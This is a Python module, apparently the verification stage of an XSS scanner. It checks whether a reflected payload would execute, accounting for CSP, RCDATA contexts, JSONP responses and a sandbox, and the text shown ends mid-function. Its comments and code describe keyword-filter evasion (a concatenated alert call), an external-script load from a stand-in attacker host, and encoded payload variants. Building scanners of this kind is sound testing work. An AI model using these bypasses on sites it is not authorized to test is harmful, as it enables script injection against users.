"""Verification: confirm a reflected payload actually executes (not just echoes).

Two layers:
  1. Semantic confirmation (always on, zero deps): inject a unique token into
     the payload's alert() call; if the token reflects back *inside an
     executable context* (script block/string, event handler, javascript: URI),
     the reflection is exploitable, not escaped.
  2. Headless confirmation (optional): if Playwright is installed, actually
     render the response in a real browser and capture the dialog event. This
     is the strongest proof and also catches DOM/event-trigger XSS.
"""
from __future__ import annotations

import base64
import binascii
import html
import os
import re
import unicodedata
import urllib.parse

from . import context as ctx
from .logger import get_logger
from .parser_utils import bs_parser as _bs_parser

_log = get_logger("verifier")

#: Every exception the sandbox gate has swallowed, kept visible on purpose.
#: A gate that throws silently is a gate that is off -- so this is both the
#: log line and the thing `tests/test_sandbox_gate.py` asserts stays empty.
SANDBOX_GATE_ERRORS: list[str] = []

_TOKEN_RE = re.compile(r"alert\((?:1|0|)\)")

# Phase 168: where a reflected `javascript:` URL actually runs.  Measured with
# benchmark/sink_execution.py (headless Chromium, 2026-09-18) -- the old rule
# accepted ANY element's href/src, so <img src=javascript:...> was reported
# with a "(marker executed)" claim while executing nothing.
_JS_URI_EXECUTES = {("iframe", "src"), ("frame", "src")}
# Activation-gated: the sink is real but the trigger is a user action.  The
# anchor case is measured (it does not run on load, on a synthetic click, or
# even on a trusted click in that harness, yet a javascript: href IS the
# classic click-triggered XSS); form/button/input are the same class by
# construction (a submit is the activation).
_JS_URI_ACTIVATION = {("a", "href"), ("area", "href"),
                      ("form", "action"), ("button", "formaction"),
                      ("input", "formaction")}
# Match alert(<anything-not-paren>) so we can token-mark ALL alert variants,
# not just alert(1)/alert(0)/alert().  This covers alert(document.domain),
# alert(document.cookie), alert('xss'), etc.  The second alternative marks
# the tagged-template call alert`...` (Phase 32): it executes WITHOUT
# parentheses, so the generator uses it when ( ) are stripped/encoded.
_ALERT_CALL_RE = re.compile(r"alert\s*\(([^()]*)\)|alert\s*`([^`]*)`")

# RCDATA elements: content is treated as text by browsers, HTML tags inside
# are NOT parsed/executed.  A <script> or <img onerror> inside these is inert.
_RCDATA_TAGS = frozenset(["textarea", "title", "xmp", "iframe", "noembed",
                          "noframes", "noscript"])


# Phase 166: the concatenated callable.  A keyword filter typically rewrites a
# LITERAL callable -- benchmark filter_keywords rewrites
# alert|prompt|confirm|eval|function|setTimeout|setInterval|fetch|XMLHttpRequest
# followed by "(" into "blocked(" -- while letting this form through, which is
# exactly why the payloads that survived such a filter could never carry the
# marker: stamping required a literal callable.
_CONCAT_CALL = "window['ale'+'rt']"
# An on*= attribute value / a javascript: URI code section, so an unarmed
# payload's own execution point can be armed with the concat stamp.
_ON_HANDLER_RE = re.compile(
    r"(\son[a-z]+\s*=\s*)(?:\"([^\"]*)\"|'([^']*)'|([^\s>]+))", re.I)
_JS_URI_RE = re.compile(r"javascript\s*:[^\s\"'>]*", re.I)


def mark(payload: str, token: str, style: str = "plain") -> str:
    """Inject `token` into the payload's alert() call so we can track it.

    Replaces the first alert(...) call's argument with the token so the
    verifier can confirm the payload executed (not just echoed).  Handles
    alert(1), alert(document.domain), alert('msg'), and the paren-free
    tagged-template form alert`1` (Phase 32).

    ``style="concat"`` stamps with ``window['ale'+'rt']('token')`` instead: a
    keyword filter cannot rewrite that (there is no literal callable followed
    by a paren), so it is the only way to confirm a target that neuters
    literal callables.  When the payload carries no callable at all, the
    stamp is appended to its own execution point (an on*= handler value or a
    javascript: URI) -- the structural gate only needs the token INSIDE the
    handler/URI value, not inside a call.

    ``style="regex"`` stamps with ``alert(/token/)`` -- no quote characters at
    all.  Phase 262: targets that escape or strip ``'``/``"`` rewrite the
    normal ``alert('token')`` into invalid JS (``alert(\\'token\\')``) or drop
    the quotes (``alert(token)``).  A regex literal is a valid JS expression
    that carries the token verbatim through both transformations.
    """
    if style == "regex":
        def _sub_regex(m):
            return f"alert(/{token}/)"
        return _ALERT_CALL_RE.sub(_sub_regex, payload, count=1)
    if style == "concat":
        if _ALERT_CALL_RE.search(payload):
            return _ALERT_CALL_RE.sub(
                lambda m: (f"{_CONCAT_CALL}('{token}')"
                           if m.group(1) is not None
                           else f"{_CONCAT_CALL}`{token}`"),
                payload, count=1)
        stamp = f";{_CONCAT_CALL}('{token}')"

        def _arm_handler(m):
            # Append INSIDE a quoted value: appending after the closing quote
            # leaves a stray statement in the tag, so the token would sit
            # outside the handler value and prove nothing.
            val = m.group(2) or m.group(3) or m.group(4) or ""
            if val[:1] in ("'", '"') and val[-1:] == val[:1]:
                return f"{m.group(1)}{val[:-1]}{stamp}{val[-1]}"
            return f"{m.group(1)}{val}{stamp}"

        out, n_on = _ON_HANDLER_RE.subn(_arm_handler, payload, count=1)
        if n_on:
            return out
        out, n_js = _JS_URI_RE.subn(
            lambda m: m.group(0).rstrip() + stamp, payload, count=1)
        if n_js:
            return out
        return payload

    def _sub(m):
        if m.group(1) is not None:
            return f"alert('{token}')"
        return f"alert`{token}`"
    return _ALERT_CALL_RE.sub(_sub, payload, count=1)


def _attribute_hosting_token(soup, token: str):
    """(element, attribute) whose VALUE contains the token, else None.

    Phase 168: distinguishes "the token is markup" from "the token is inside an
    attribute value that happens to contain markup-looking text".
    """
    try:
        for tag in soup.find_all(True):
            for attr, val in (tag.attrs or {}).items():
                if isinstance(val, list):
                    val = " ".join(str(v) for v in val)
                if isinstance(val, str) and token in val:
                    return f"{(tag.name or '?').lower()}[{attr.lower()}]"
    except Exception:
        return None
    return None


def _is_in_rcdata(tag) -> bool:
    """Check if a BeautifulSoup tag is inside an RCDATA ancestor."""
    parent = tag.parent
    while parent:
        if parent.name and parent.name.lower() in _RCDATA_TAGS:
            return True
        parent = parent.parent
    return False


def _in_rcdata_raw(html_text: str, token_idx: int) -> bool:
    """Raw-text check: is the token position inside an RCDATA element?

    Scans backwards from token_idx for an unclosed <textarea>/<title>/<xmp>
    opening tag.  This catches cases where BeautifulSoup's structural check
    was bypassed but the token is still in an inert RCDATA context.
    """
    before = html_text[:token_idx].lower()
    for tag_name in ("textarea", "title", "xmp"):
        open_tag = f"<{tag_name}"
        close_tag = f"</{tag_name}>"
        last_open = before.rfind(open_tag)
        if last_open == -1:
            continue
        # Check if there's a closing tag between the open and the token
        close_between = before.find(close_tag, last_open)
        if close_between == -1:
            # No closing tag found → token is inside this RCDATA element
            return True
    return False


def _csp_blocks_family(headers: dict | None, family: str,
                       html: str | None = None) -> bool:
    """Whether CSP stops inline script of ONE delivery family.

    Delegated to :mod:`csp` because the answer depends on which directive
    governs the family: ``script-src-elem`` / ``script-src-attr`` REPLACE
    ``script-src`` for their own delivery type, and a nonce inert-izes
    ``'unsafe-inline'`` only in the list that carries it.  Reading
    ``script-src`` alone got both directions wrong -- it refuted a reflected
    ``on*`` handler under ``script-src 'nonce-x' 'unsafe-inline';
    script-src-attr 'unsafe-inline'`` (false negative), and it confirmed a
    reflected ``<script>`` under a host-allowlist policy that never mentions
    'unsafe-inline' at all (false positive).

    Phase 196: ``html`` lets a `<meta http-equiv="Content-Security-Policy">`
    count as the enforcing policy it is.  Measured on this host, Chromium
    silences the dialog for a meta-protected inline reflection exactly as it
    does for the header, while Report-Only (header or meta) stays inert --
    so ignoring the meta channel was a false-positive source, not a
    false-negative one.

    The nonce-leak path stays alive regardless: ``_script_nonce_allowed()``
    re-allows a script carrying a nonce the policy itself declares.
    """
    from . import csp as csp_mod
    pol = csp_mod.policies(headers, html)
    if not pol["enforcing"]:
        return False
    return csp_mod.blocks_family(pol, family)


def _csp_blocks_inline(headers: dict | None,
                       html: str | None = None) -> bool:
    """Return True if CSP blocks inline <script> execution (header or meta)."""
    return _csp_blocks_family(headers, "elem", html)


def _csp_blocks_attr(headers: dict | None,
                     html: str | None = None) -> bool:
    """Return True if CSP blocks ``on*`` event-handler attributes."""
    return _csp_blocks_family(headers, "attr", html)


def _csp_blocks_js_uri(headers: dict | None,
                       html: str | None = None) -> bool:
    """Return True if CSP blocks javascript: URI execution.

    In modern browsers (CSP Level 2+), javascript: URIs are governed by
    script-src.  If script-src lacks 'unsafe-inline', javascript: URIs
    are blocked — same policy that blocks inline <script> and on* handlers.
    """
    return _csp_blocks_family(headers, "uri", html)


def _external_script_allowed(headers: dict | None, html: str | None,
                             src_url: str,
                             response_url: str | None = None,
                             self_anchor_ok: bool = False) -> bool:
    """Phase 267/268: is an injected external ``<script src=...>`` allowed?

    ``script-src *`` (XSSMaze cspbypass-level6) blocks inline scripts and
    handlers but explicitly allows network script sources, so an injected
    ``<script src=//attacker/x.js>`` is the working vector.  Phase 268 adds
    the same-origin case: ``script-src 'self'`` permits a relative or
    same-origin script URL (XSSMaze nonce-level3), but only when the caller
    tells us the response URL so the relative ``src`` can be resolved.
    Returns True only when every enforcing policy allows the URL's
    host/scheme; with no CSP at all it returns False because this helper only
    exists for the CSP external-script cases (the normal inline ladder already
    covers no-CSP pages).
    """
    import urllib.parse
    from . import csp as csp_mod

    pol = csp_mod.policies(headers, html)
    policies = [p for p in (pol.get("enforcing") or []) if p]
    if not policies:
        return False
    try:
        resolved = (urllib.parse.urljoin(response_url, src_url)
                    if response_url else src_url)
        parts = urllib.parse.urlsplit(resolved)
        base = (urllib.parse.urlsplit(response_url)
                if response_url else None)
    except Exception:
        return False

    def _origin(p):
        if p is None:
            return None
        port = p.port
        if port is None:
            port = 443 if (p.scheme or "").lower() == "https" else 80
        return ((p.scheme or "").lower(), (p.hostname or "").lower(), port)

    host = (parts.hostname or "").lower()
    scheme = (parts.scheme or "").lower()
    if not host:
        return False
    src_origin = _origin(parts)
    for policy in policies:
        directives = csp_mod.parse_csp(policy)
        sources = csp_mod.family_sources(directives, "elem")
        if not sources:
            continue
        allowed = False
        for source in sources:
            low = source.lower()
            if low == "'self'":
                # Require both a resolvable response URL and at least one
                # pre-existing same-origin <script src> in the page.  A lone
                # injected script on a plain ``script-src 'self'`` page has
                # no proven same-origin JS gadget/sink (Phase 268 lab FP
                # guard); XSSMaze nonce-level3 already loads /js/app.js.
                if (self_anchor_ok and base is not None
                        and src_origin == _origin(base)):
                    allowed = True
                    break
                continue
            if low == "*":
                # A scheme-relative URL inherits the page's scheme; without
                # a response URL it may be either http/https (legacy tests
                # call this helper with no response_url).
                eff_scheme = scheme or ((base.scheme or "").lower()
                                        if base is not None else "")
                if eff_scheme in ("", "http", "https"):
                    allowed = True
                    break
                continue
            if low.startswith("'") or low.endswith(":"):
                if low.endswith(":") and scheme and low[:-1] == scheme:
                    allowed = True
                    break
                continue
            src_host = ""
            src_scheme = ""
            src_port = None
            try:
                parsed = urllib.parse.urlsplit(
                    low if "://" in low else "//" + low)
                src_scheme = (parsed.scheme or "").lower()
                src_host = (parsed.hostname or "").lower()
                src_port = parsed.port
            except Exception:
                continue
            if src_scheme and scheme and src_scheme != scheme:
                continue
            if not src_host:
                continue
            host_ok = False
            if src_host.startswith("*."):
                host_ok = (host.endswith(src_host[1:])
                           or host == src_host[2:])
            elif src_host == host:
                host_ok = True
            if not host_ok:
                continue
            if src_port is not None:
                eff_port = parts.port
                if eff_port is None:
                    eff_port = 443 if scheme == "https" else 80
                if src_port != eff_port:
                    continue
            allowed = True
            break
        if not allowed:
            return False
    return True


def _token_in_js_string(script_text: str, token: str) -> bool:
    """Heuristic: is the token trapped inside a JS string literal in a
    non-executable position?

    Returns True only when the token is inside a string that is part of a
    variable/property ASSIGNMENT (var x = "...token...") meaning the payload
    failed to break out.  Returns False when the token is inside a function
    call argument like alert("token") which IS the executable payload.
    """
    idx = script_text.find(token)
    if idx == -1:
        return False

    # First: if there's a dangerous function call containing the token that
    # is NOT itself inside a string, the payload IS executable.
    # Check for alert/prompt/confirm/eval calls with the token as argument.
    dangerous_call = re.search(
        r"(?:alert|prompt|confirm|eval|setTimeout|setInterval|Function)\s*\([^)]*"
        + re.escape(token), script_text, re.I)
    if dangerous_call:
        # Verify the function call itself is not inside a string.
        call_start = dangerous_call.start()
        before_call = script_text[:call_start]
        # Count unescaped quotes before the function call
        dq = _count_unescaped_quotes(before_call, '"')
        sq = _count_unescaped_quotes(before_call, "'")
        if dq % 2 == 0 and sq % 2 == 0:
            # Function call is in code position → executable
            return False

    # Check if token is inside a string literal (between quotes)
    before = script_text[:idx]
    in_dq_string = (_count_unescaped_quotes(before, '"') % 2 == 1)
    in_sq_string = (_count_unescaped_quotes(before, "'") % 2 == 1)

    if in_dq_string or in_sq_string:
        quote_char = '"' if in_dq_string else "'"
        # Check what precedes the opening quote: if it's an assignment (= "
        # or : ") then the token is trapped in a data string.
        # Find the opening quote position
        open_pos = _find_opening_quote(before, quote_char)
        if open_pos >= 0:
            # Look at what's before the opening quote
            pre_quote = before[:open_pos].rstrip()
            # Assignment patterns: = "...", : "...", ("..." as function arg
            if pre_quote.endswith('=') or pre_quote.endswith(':'):
                # Verify string is properly closed after token
                after = script_text[idx + len(token):]
                if _has_closing_quote(after, quote_char):
                    return True
            # If preceded by ( it's likely a function argument - could be
            # alert("token") which is executable, so don't trap it.
        # Fallback: if in string and string is closed, consider trapped
        after = script_text[idx + len(token):]
        if _has_closing_quote(after, quote_char):
            # But only if there's no unescaped </script> after the token
            # (which would indicate a successful breakout)
            if "</script>" not in after.split(quote_char)[0].lower():
                return True

    return False


def _count_unescaped_quotes(text: str, quote: str) -> int:
    """Count unescaped occurrences of quote char in text."""
    count = 0
    i = 0
    while i < len(text):
        if text[i] == '\\' and i + 1 < len(text):
            i += 2
            continue
        if text[i] == quote:
            count += 1
        i += 1
    return count


def _find_opening_quote(before: str, quote: str) -> int:
    """Find the position of the last unescaped opening quote in before."""
    positions = []
    i = 0
    while i < len(before):
        if before[i] == '\\' and i + 1 < len(before):
            i += 2
            continue
        if before[i] == quote:
            positions.append(i)
        i += 1
    # The opening quote is the last one that makes the count odd
    # (i.e., the one that opened the current string)
    if len(positions) % 2 == 1:
        return positions[-1]
    return -1


def _has_closing_quote(after: str, quote: str) -> bool:
    """Check if there's an unescaped closing quote in the text after token."""
    i = 0
    while i < len(after):
        if after[i] == '\\' and i + 1 < len(after):
            i += 2
            continue
        if after[i] == quote:
            return True
        i += 1
    return False


def _extract_script_block(html_text: str, token_idx: int) -> str | None:
    """Extract the text content of the <script> block containing token_idx.

    Uses HTML parsing semantics: <script> opens a raw-text element that
    extends until the FIRST </script> (inner <script> tags are just text).
    Returns the text between the opening tag and closing tag, or None.
    """
    lower = html_text.lower()
    # Find all <script> opening tags before the token
    search_start = 0
    best_tag_end = -1
    while True:
        pos = lower.find("<script", search_start)
        if pos == -1 or pos > token_idx:
            break
        # Find end of this opening tag
        tag_end = html_text.find(">", pos)
        if tag_end == -1:
            break
        # Find the closing </script> for THIS script element
        close_pos = lower.find("</script>", tag_end)
        if close_pos == -1:
            # No closing tag; this script extends to end of document
            best_tag_end = tag_end
            break
        if close_pos >= token_idx:
            # Token is between this script's open and close → this is our block
            best_tag_end = tag_end
            break
        # Token is after this script's close → try next script tag
        search_start = close_pos + 9  # len("</script>")

    if best_tag_end == -1:
        return None
    # Extract text between opening tag end and closing tag (or end of text)
    close_pos = lower.find("</script>", best_tag_end)
    if close_pos == -1:
        return html_text[best_tag_end + 1:]
    return html_text[best_tag_end + 1: close_pos]


def _script_nonce_allowed(script_tag, headers, html: str | None = None) -> bool:
    """Phase 36: a script whose nonce is declared by the page's own CSP
    is ALLOWED to execute (the nonce-leak exploitation path).

    If the server rotates nonces per request, the injected script's nonce
    will NOT match the fresh response header and this returns False --
    which is exactly the real-browser behavior we want to mirror.

    Phase 196: the nonce may be declared by any enforcing policy the browser
    acts on -- the response header OR a `<meta http-equiv=...>` in the body.
    """
    sn = (script_tag.get("nonce") or "").strip("'\" ")
    if not sn or not (headers or html):
        return False
    try:
        from . import csp as csp_mod
        declared = [n.strip("'\" ")
                    for policy in csp_mod.policies(headers, html)["enforcing"]
                    for n in csp_mod.extract_nonces_from_csp(policy)]
        return sn in declared
    except Exception:
        return False


_TOKEN_IN_PAYLOAD_RE = re.compile(r"xssv_[0-9a-f]{3,8}")


def payload_survived(response_text: str, payload: str) -> bool:
    """Did the payload survive the round trip, or only its token?

    Phase 165.  ``verify_semantic`` confirms on the token plus a structural
    context, which is the right question for "did this land somewhere
    executable" -- but it is blind to a server that REWRITES the payload while
    leaving the token alone.  Measured on two benchmark cases:

      * ``filter_keywords`` rewrites ``alert(`` into ``blocked(``: the finding
        was credited, and a human replaying the shipped PoC saw
        ``javascript:blocked(...)`` -- no alert, nothing to reproduce;
      * ``filter_javascript_uri`` strips a ``data:text/html,`` prefix: the
        claimed URL carrier is gone from the response.

    Neither is provable XSS.  This answers the narrower question so callers can
    keep looking for a payload that DOES survive instead of reporting one that
    does not.  The token is wildcarded: benign re-encodings of the token must
    not read as mangling, while a rewritten callable or a dropped scheme must.
    """
    if not response_text or not payload:
        return False
    for cand in _survival_candidates(payload):
        # Phase 261: the compact truncation probe uses a shorter xssv_ token
        # (3 hex chars) so the whole payload fits a 30-char slice.  Preserve
        # the exact token width instead of widening every wildcard to 8.
        pat = _TOKEN_IN_PAYLOAD_RE.sub(
            lambda m: "xssv_[0-9a-f]{%d}" % (len(m.group(0)) - 5),
            re.escape(cand))
        try:
            if re.search(pat, response_text):
                return True
        except re.error as e:                            # pragma: no cover
            # Fail CLOSED, and say so.  This is the gate that exists to stop
            # "the payload came back, therefore exploitable" -- returning True
            # here meant an unanswerable survival question was resolved in the
            # direction that manufactures a finding, which is the one direction
            # this function was written to refuse.  `pat` is built from
            # re.escape(), so this is near-unreachable by construction; the
            # warning is there so "near" is never read as "never".
            _log.warning("payload survival check inconclusive (regex error: %s);"
                         " not treating it as survived", e)
            return False
    return False


def _survival_candidates(payload: str) -> list:
    """The forms a payload may legitimately come back in.

    The TRANSPORT encoding is not the reflected form: a transform that
    percent-encodes the payload to slip past a naive filter is decoded by the
    app and reflected DECODED (measured: tests/test_async_budget.py's
    "naivewaf" fixture), and a pre-encoded base64 container is decoded and
    reflected as its inner payload (tests/test_async_pipeline.py).  Comparing
    only the sent form rejected both -- the gate was too strict, not the
    targets safe.
    """
    out = {payload,
           urllib.parse.quote(payload, safe=""),
           urllib.parse.quote_plus(payload, safe="")}
    # Phase 263: apps may URL-decode several layers (XSSMaze
    # realworld-encoding-level1 is four total decodes on the wire; the value
    # stored in the variant is already percent-encoded three times).  Walk
    # the unquote chain until it stops changing, bounded to four rounds.
    try:
        cur = payload
        for _ in range(4):
            nxt = urllib.parse.unquote(cur)
            if nxt == cur:
                break
            out.add(nxt)
            cur = nxt
    except Exception:
        pass
    # base64 containers, in BOTH alphabets and up to two rounds: the
    # pre-encoded layer and its fixtures use the URL-safe alphabet without
    # padding (see tests/test_async_pipeline.py's decode fixture), which the
    # standard alphabet cannot read.
    for cur in (payload, payload.replace("-", "+").replace("_", "/")):
        dec = cur
        for _ in range(2):
            try:
                pad = dec + "=" * (-len(dec) % 4)
                nxt = base64.b64decode(pad, validate=True).decode(
                    "utf-8", "replace")
            except (ValueError, binascii.Error, UnicodeDecodeError):
                # Narrow on purpose: a broad except here swallowed a NameError
                # (this module only imported base64 locally back then) and the
                # helper silently produced no base64 candidates at all --
                # measured as test_async_pipeline's pre-encode failure.
                break
            if not nxt or nxt == dec or not nxt.isprintable():
                break
            dec = nxt
            out.add(dec)
            # Phase 263: base64-of-URL-encoded payloads are decoded by the app
            # in that order (XSSMaze realworld-encoding-level4).  Add the
            # URL-decoded inner form as a survival candidate too.
            try:
                u1 = urllib.parse.unquote(dec)
                out.add(u1)
                out.add(urllib.parse.unquote(u1))
            except Exception:
                pass
            for part in re.findall(r'"[^"]*?<[^"]*?"', dec):
                out.add(part.strip('"'))
    # Phase 263: server-side Unicode NFKC normalisation (fullwidth -> ASCII)
    # and HTML-entity decoding (``&lt;`` / ``&#39;`` -> ``<`` / ``'``) change
    # the reflected spelling back into executable markup.  Add those decoded
    # forms so the survival gate checks what the response actually contains
    # instead of rejecting every encoded variant that succeeded.
    expanded = set(out)
    for cand in out:
        try:
            for _ in range(2):
                unescaped = html.unescape(cand)
                if unescaped == cand:
                    break
                expanded.add(unescaped)
                cand = unescaped
            norm = unicodedata.normalize("NFKC", cand)
            expanded.add(norm)
            expanded.add(html.unescape(norm))
        except Exception:
            continue
    return [c for c in expanded if c]
    return False


#: Contexts the HTML sandbox is NOT allowed to veto.  `mutation_xss` is decided
#: by a parse->serialise->re-parse that depends on a sanitizer in the middle,
#: `template_angular` by a framework compiler, `css_context` by a CSS parser --
#: none of which `sandbox.py` models, so "inert" from it would be an opinion the
#: sandbox is not qualified to hold.
_SANDBOX_EXEMPT_CONTEXTS = frozenset({
    "mutation_xss", "template_angular", "css_context",
    # Phase 267: external <script src> is confirmed from the injected tag +
    # the CSP source list (wildcard/scheme/host), not from inline text; the
    # static sandbox does not fetch external scripts and cannot judge it.
    "external_script",
    # Phase 267: a pure JavaScript response (JSONP endpoint) has no HTML
    # node tree for the HTML sandbox to judge; confirmation is a direct
    # alert/prompt/confirm call carrying the token in the JS response body.
    "js_response",
})


def _js_code_state_at(text: str, pos: int) -> str:
    """Return the JS lexical state immediately before ``pos``.

    ``"code"`` means a danger call there is executable.  A quoted string,
    template literal, line comment or block comment means the matched
    ``alert('token')`` text is inert data, not a call (Phase 275: a JSONP
    endpoint echoing a payload inside ``var x = "...";`` must not confirm).
    The scan is single-pass and bounded to ``pos`` -- good enough for the
    short JS/JSONP bodies this gate handles, and deliberately conservative
    (unterminated strings/comments return their non-code state).
    """
    n = len(text)
    state = "code"
    i = 0
    limit = min(pos, n)
    while i < limit:
        ch = text[i]
        nxt = text[i + 1] if i + 1 < n else ""
        if state == "code":
            if ch in "'\"`":
                state = ch
            elif ch == "/" and nxt == "/":
                state = "line_comment"
                i += 2
                continue
            elif ch == "/" and nxt == "*":
                state = "block_comment"
                i += 2
                continue
        elif state in ("'", '"', "`"):
            if ch == "\\":
                i += 2
                continue
            if ch == state:
                state = "code"
        elif state == "line_comment":
            if ch in "\r\n":
                state = "code"
        elif state == "block_comment":
            if ch == "*" and nxt == "/":
                state = "code"
                i += 2
                continue
        i += 1
    return state


def verify_semantic(response_text: str, token: str,
                    response_headers: dict | None = None,
                    response_url: str | None = None) -> dict:
    """Return confirmation based on where the token reflected.

    Wraps `_verify_semantic_impl` with the Phase 169 HTML sandbox, which may
    change the verdict in either direction, under **different guards in each**:

      veto    confirmed -> not confirmed, when the sandbox proves no executable
              node carries the token.  Allowed regardless of CSP (a policy can
              only make markup *less* able to run, so "nothing in this tree
              runs" survives any policy) but skipped when the confirmation came
              from a mechanism the sandbox does not model -- `_SANDBOX_EXEMPT_
              CONTEXTS`.
      promote not confirmed -> confirmed, when the sandbox finds a live node and
              this module's own context model mis-read the shape (the
              `<svg><style>` family).  Requires the CSP to be *known absent*,
              because claiming execution is the direction a policy can refute.

    `response_headers=None` means the caller never looked, which is not the same
    evidence as `{}`; promotion needs one of the two, the veto needs neither.

    The measurement behind all of this is
    `benchmark/results/browser_dom_oracle.json` -- 900 browser-recorded
    (payload x context x sink) cases, replayed by
    `tests/test_sandbox_fidelity.py`, where the sandbox's inert verdict has
    never contradicted Chromium and its live verdict has never over-claimed.

    Set XSS_SANDBOX_GATE=0 to get the pre-sandbox behaviour exactly, which is
    how a benchmark regression gets bisected.

    Args:
        response_text: The HTTP response body.
        token: The unique verification token injected into the payload.
        response_headers: Optional dict of HTTP response headers. Used to
            detect CSP policies that block inline script execution.
        response_url: Optional URL of the response, used to resolve relative
            ``<script src>`` values against a CSP ``'self'`` source.
    """
    # Phase 267: HTML5 treats ``--!>`` as a comment terminator just like
    # ``-->`` (XSSMaze commentinj-level5).  lxml/BeautifulSoup only knows
    # ``-->``, so normalize the HTML5 spelling before BOTH the structural
    # verifier and the sandbox judge see the document.  Both phases, structural
    # confirmation and the sandbox gate, see this same normalized copy.
    parsed_text = (response_text.replace("--!>", "-->")
                   if "--!>" in (response_text or "") else response_text)
    verdict = _verify_semantic_impl(parsed_text, token, response_headers,
                                    response_url=response_url)
    # Phase 267: JavaScript (JSONP) responses are judged as script text, not
    # as an HTML DOM; the HTML sandbox must neither veto nor promote them.
    if verdict.get("context") == "js_response":
        return verdict
    if os.environ.get("XSS_SANDBOX_GATE", "1") == "0":
        return verdict
    headers = response_headers or {}
    csp_known = response_headers is not None
    # Phase 196: what gates promotion is an ENFORCING policy -- from the
    # header or from <meta http-equiv=Content-Security-Policy>.  Report-Only
    # used to count here and it must not: it blocks nothing (measured, both
    # channels), so refusing to promote under a report-only policy was a
    # false negative the browser would not have.
    from . import csp as _csp_gate_mod
    csp_present = bool(_csp_gate_mod.policies(
        headers, parsed_text)["enforcing"])
    try:
        from .sandbox import judge
        sv = judge(parsed_text, token, sink="parser")
    except Exception as exc:
        # Keep the pre-sandbox verdict -- a scan must not die on one response.
        # But say so, loudly and once: a gate that silently throws is a gate
        # that has stopped working while every number still looks green.
        # `SANDBOX_GATE_ERRORS` is asserted on in the tests.
        SANDBOX_GATE_ERRORS.append(f"{type(exc).__name__}: {exc}")
        if len(SANDBOX_GATE_ERRORS) <= 3:
            _log.error("sandbox gate raised %s: %s -- verdict left un-gated for "
                       "this response; the gate is effectively off",
                       type(exc).__name__, exc)
        return verdict

    if verdict.get("confirmed"):
        # The veto side.  Skipped where the confirmation rests on a mechanism
        # the sandbox does not model -- then "inert" from it is an opinion it is
        # not qualified to hold.
        if verdict.get("context") in _SANDBOX_EXEMPT_CONTEXTS:
            return verdict
        # A CSP header does NOT block this veto.  A policy can only make markup
        # *less* able to execute, never turn a node the parser made inert into a
        # live one, so "no executable node carries the token" stands regardless.
        if sv.state == "inert":
            return {"confirmed": False, "context": verdict.get("context"),
                    "detail": f"sandbox: {sv.reason}",
                    "sandbox_state": sv.state,
                    "sandbox_evidence": sv.evidence}
        return verdict

    # The mirror case, and the reason the gate runs both ways.  This module's
    # context model reads the *content* of `<svg><style>` as CSS, so a payload
    # that broke out of foreign content and is live in the tree comes back not
    # confirmed -- `<svg><style><img onerror=...>`, one of the most-pasted
    # vectors there is, was a false negative.  The sandbox decides that case on
    # namespace and break-out rules instead of on the enclosing tag name, and it
    # is measured to over-claim nothing, so where it reports live with no
    # activation gate the not-confirmed verdict is the one to distrust.
    # `_SANDBOX_EXEMPT_CONTEXTS` guards only the veto: a not-confirmed
    # `css_context` reading is precisely what this branch exists to correct.
    #
    # Promotion, unlike veto, is gated on the CSP being *known*.  CSP can only
    # remove execution, so an absent-or-unread policy is a precondition of
    # claiming execution -- and a caller that passed no headers at all tells us
    # nothing, which is why `csp_known` is not the same test as `csp_present`.
    # (Measured: promoting with `{}` headers "confirms" the three defended
    # `neg-csp-*` cases, whose strict policy is exactly why they are defended.)
    if csp_present or not csp_known:
        return verdict
    if sv.state == "live" and not sv.activation:
        return {"confirmed": True, "context": sv.node.name if sv.node
                else "html_element",
                "detail": f"sandbox: {sv.reason}",
                "sandbox_state": sv.state,
                "sandbox_evidence": sv.evidence}
    return verdict


def _verify_semantic_impl(response_text: str, token: str,
                          response_headers: dict | None = None,
                          response_url: str | None = None) -> dict:
    """Confirmation based on where the token reflected, before the sandbox gate.

    Uses a real HTML parser (not naive regex) so a transform that merely
    *breaks the tag name* to slip past a string-WAF is NOT counted as a real
    execution: e.g. `<\\tscript>` is parsed as text, not a script element, so
    it is reported as non-executable. This keeps confirmation meaningful.
    """
    idx = response_text.find(token)
    if idx == -1:
        return {"confirmed": False, "context": None,
                "detail": "token not reflected"}

    # -- CSP gate: if a strict Content-Security-Policy blocks inline scripts,
    #    reflected <script>/on* handlers won't execute in a real browser.
    #    Both delivery channels count: the response header AND a
    #    <meta http-equiv="Content-Security-Policy"> in the body encoded
    #    BEFORE the token.  A meta policy parsed after an injected script
    #    cannot retroactively block that script (Phase 267, XSSMaze
    #    modern-bypass-level23 meta-CSP pre-execution race). --
    html_before_token = response_text[:idx]
    csp_blocks = _csp_blocks_inline(response_headers, html_before_token)

    # -- Raw RCDATA gate BEFORE structural parsing (Phase 35 hardening). --
    #    lxml's HTML tree fixup can hoist a tag written inside
    #    <title>/<textarea>/<xmp> up to the document top, losing the RCDATA
    #    ancestor in the bs4 tree -- the structural checks below would then
    #    confirm an inert reflection (observed as a rare polyglot_reflection
    #    false positive on RCDATA endpoints).  The raw scan is immune to
    #    that; a genuine breakout AFTER the closing tag still confirms.
    if _in_rcdata_raw(response_text, idx):
        return {"confirmed": False, "context": "html_element",
                "detail": "token reflected inside RCDATA element (inert text)"}

    # Phase 267: pure JavaScript responses (JSONP endpoints served as
    # application/javascript) have no HTML structure to parse.  A callback
    # parameter reflected into `alert\`token\`//` executes when the response
    # is loaded as a script; confirm only a direct danger-call carrying the
    # token, never a bare token echo.
    try:
        _ct = str((response_headers or {}).get("Content-Type") or "").lower()
    except Exception:
        _ct = ""
    if "javascript" in _ct or "ecmascript" in _ct:
        _js_call = re.compile(
            # Phase 267 follow-up: JSONP wrappers put the callback in an
            # expression (``/**/ typeof CALLBACK === 'function' && ...``),
            # so do not anchor at line start.  The lookbehind still rejects
            # HTML markup (``<script>alert(...)``).
            r"(?<![\"'`\\>])\b(?:alert|prompt|confirm)\s*[\(\`]\s*['\"\`]?"
            + re.escape(token))
        for _m in _js_call.finditer(response_text):
            # Phase 275: reject danger calls that live inside a JS string /
            # template literal / comment -- a JSONP page that echoes a
            # payload in ``var x = "...";`` or ``/* ... */`` is inert even
            # though the text matches ``alert('token')``.
            if _js_code_state_at(response_text, _m.start()) != "code":
                continue
            return {"confirmed": True, "context": "js_response",
                    "detail": "token passed to a danger call in a JavaScript "
                              "(JSONP) response body"}
        return {"confirmed": False, "context": "js_response",
                "detail": "token in JavaScript response but not as a "
                          "top-level danger call (HTML parsing does not apply)"}

    # -- Structural confirmation (authoritative) -------------------------
    token_attr_host = None
    try:
        from bs4 import BeautifulSoup
